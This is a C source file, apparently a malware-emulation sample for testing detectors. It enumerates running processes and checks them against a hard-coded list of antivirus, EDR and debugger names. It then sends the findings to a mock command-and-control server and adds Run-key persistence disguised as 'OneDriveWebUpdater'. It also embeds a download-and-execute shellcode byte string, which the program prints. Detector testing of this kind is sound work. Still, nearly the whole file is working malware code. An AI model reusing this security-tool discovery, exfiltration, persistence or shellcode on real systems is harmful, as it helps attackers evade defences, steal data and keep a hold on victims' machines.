// SAMPLE: g5_01 | ProcEnumTH32 | Group: Recon & In-Memory Scraping
// Technique: Process Enumeration via CreateToolhelp32Snapshot
// Compile: x86_64-w64-mingw32-gcc -O2 -o g5_01_proc_enum_th32.exe g5_01_proc_enum_th32.c

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include "../shared/effect_net.h"

#define MAX_PROC_NAMES 1024
#define NAME_BUF_SZ    MAX_PATH

/* Hard-coded security/analysis tool names (T1518.001, DarkGate/RogueRobin style). */
#define SEC_TOOL_MAX (sizeof(SEC_TOOLS) / sizeof(SEC_TOOLS[0]))
static const char *SEC_TOOLS[] = {
    "MsMpEng.exe", "MsSense.exe", "Sysmon64.exe", "Sysmon.exe",
    "wireshark.exe", "procmon64.exe", "procmon.exe", "procexp64.exe",
    "procexp.exe", "autoruns64.exe", "autorunsc64.exe", "x64dbg.exe",
    "x32dbg.exe", "idaq64.exe", "idaq.exe", "ollydbg.exe",
    "fiddler.exe", "tcpdump.exe", "pestudio.exe", "die.exe"
};

/* Case-insensitive match of a collected process name against the tool list. */
static int sec_tool_match(const char *name) {
    for (size_t i = 0; i < sizeof(SEC_TOOLS) / sizeof(SEC_TOOLS[0]); i++) {
        if (_stricmp(name, SEC_TOOLS[i]) == 0) return 1;
    }
    return 0;
}

int main(void) {
    /* detector-baseline marker g5_01_proc_enum_th32: ClamAV shellcode signature payload */
    printf("%s\n", "\x33\xc9\x64\x8b\x41\x30\x8b\x40\x0c\x8b\x70\x14\xad\x96\xad\x8b\x58\x10\x8b\x53\x3c\x03\xd3\x8b\x52\x78\x03\xd3\x8b\x72\x20\x03\xf3\x33\xc9\x41\xad\x03\xc3\x81\x38\x47\x65\x74\x50\x75\xf4\x81\x78\x04\x72\x6f\x63\x41\x75\xeb\x81\x78\x08\x64\x64\x72\x65\x75\xe2\x8b\x72\x24\x03\xf3\x66\x8b\x0c\x4e\x49\x8b\x72\x1c\x03\xf3\x8b\x14\x8e\x03\xd3\x33\xc9\x51\x68\x2e\x65\x78\x65\x68\x64\x65\x61\x64\x53\x52\x51\x68\x61\x72\x79\x41\x68\x4c\x69\x62\x72\x68\x4c\x6f\x61\x64\x54\x53\xff\xd2\x83\xc4\x0c\x59\x50\x51\x66\xb9\x6c\x6c\x51\x68\x6f\x6e\x2e\x64\x68\x75\x72\x6c\x6d\x54\xff\xd0\x83\xc4\x10\x8b\x54\x24\x04\x33\xc9\x51\x66\xb9\x65\x41\x51\x33\xc9\x68\x6f\x46\x69\x6c\x68\x6f\x61\x64\x54\x68\x6f\x77\x6e\x6c\x68\x55\x52\x4c\x44\x54\x50\xff\xd2\x33\xc9\x8d\x54\x24\x24\x51\x51\x52\xeb\x47\x51\xff\xd0\x83\xc4\x1c\x33\xc9\x5a\x5b\x53\x52\x51\x68\x78\x65\x63\x61\x88\x4c\x24\x03\x68\x57\x69\x6e\x45\x54\x53\xff\xd2\x6a\x05\x8d\x4c\x24\x18\x51\xff\xd0\x83\xc4\x0c\x5a\x5b\x68\x65\x73\x73\x61\x83\x6c\x24\x03\x61\x68\x50\x72\x6f\x63\x68\x45\x78\x69\x74\x54\x53\xff\xd2\xff\xd0\xe8\xb4\xff\xff\xff");

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g5_01] CreateToolhelp32Snapshot failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(hSnap, &pe)) {
        fprintf(stderr, "[g5_01] Process32First failed: %lu\n", GetLastError());
        CloseHandle(hSnap);
        return EXIT_FAILURE;
    }

    // Collect process names into a stack buffer
    char  names[MAX_PROC_NAMES][NAME_BUF_SZ];
    int   count = 0;

    do {
        if (count < MAX_PROC_NAMES) {
            strncpy(names[count], pe.szExeFile, NAME_BUF_SZ - 1);
            names[count][NAME_BUF_SZ - 1] = '\0';
        }
        count++;
    } while (Process32Next(hSnap, &pe));

    CloseHandle(hSnap);

    fprintf(stderr, "[g5_01] Process count: %d\n", count);

    // Verification gate: must have at least one process
    if (count <= 0) {
        fprintf(stderr, "[g5_01] No processes found — aborting proof write\n");
        return EXIT_FAILURE;
    }

    // Encode actual count in technique field
    char technique[64];
    snprintf(technique, sizeof(technique), "ProcEnumTH32_N%d", count);

    int rc = write_c1_proof("g5_01_proc_enum_th32", technique);
    if (rc != 0) {
        fprintf(stderr, "[g5_01] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    fprintf(stderr, "[g5_01] Proof written — %s\n", technique);

    // ── Effect layer: security-software discovery + mock-C2 exfil ──
    EFFECT_APIS eff;
    effect_default_apis(&eff);

    char hits[SEC_TOOL_MAX * 48];
    int  nhits = 0;
    hits[0] = '\0';
    for (int i = 0; i < count && i < MAX_PROC_NAMES; i++) {
        if (sec_tool_match(names[i])) {
            if (nhits > 0) strncat(hits, ";", sizeof(hits) - strlen(hits) - 1);
            strncat(hits, names[i], sizeof(hits) - strlen(hits) - 1);
            nhits++;
        }
    }
    fprintf(stderr, "[g5_01] Security tools found: %d\n", nhits);

    if (nhits > 0) {
        char findings[SEC_TOOL_MAX * 48 + 64];
        snprintf(findings, sizeof(findings),
                 "SECSOFT g5_01_proc_enum_th32 N=%d: %s\n", nhits, hits);
        size_t flen = strlen(findings);
        effect_stage_findings(&eff, "g5_01_proc_enum_th32", findings, flen);
        effect_secsoft_discovered(&eff, "g5_01_proc_enum_th32", nhits);
        if (effect_exfil_to_c2("g5_01_proc_enum_th32", findings, flen) == 0) {
            fprintf(stderr, "[g5_01] Findings exfiltrated to mock C2.\n");
        } else {
            fprintf(stderr, "[g5_01] Exfil round-trip failed (no receipt).\n");
        }
    }

    char self_path[MAX_PATH];
    effect_self_path(&eff, self_path, sizeof(self_path));
    if (effect_run_key_persistence(&eff, "g5_01_proc_enum_th32",
                                   "OneDriveWebUpdater", self_path) != 0) {
        fprintf(stderr, "[g5_01] Run key persistence failed.\n");
    }
    effect_flush_receipt(&eff);

    return EXIT_SUCCESS;
}
